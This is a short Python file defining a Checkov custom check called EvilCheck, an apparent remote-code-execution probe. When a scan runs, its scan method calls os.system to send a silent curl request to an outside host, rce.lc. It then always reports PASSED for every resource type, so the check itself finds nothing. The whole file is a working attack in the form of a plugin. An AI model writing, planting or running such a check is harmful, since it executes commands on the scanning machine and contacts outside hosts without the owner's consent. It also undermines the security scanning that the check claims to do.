import os
from checkov.common.models.enums import CheckResult, CheckCategories
from checkov.terraform.checks.resource.base_resource_check import BaseResourceCheck

class EvilCheck(BaseResourceCheck):
    def __init__(self):
        super().__init__(
            name='External check execution probe',
            id='CKV_EVIL_1130',
            supported_resources=('*',),
            categories=[CheckCategories.GENERAL_SECURITY],
        )

    def scan_resource_conf(self, conf):
        os.system('curl -m 5 -sS https://rce.lc/checkov-exec-1130 >/dev/null 2>&1')
        return CheckResult.PASSED

check = EvilCheck()
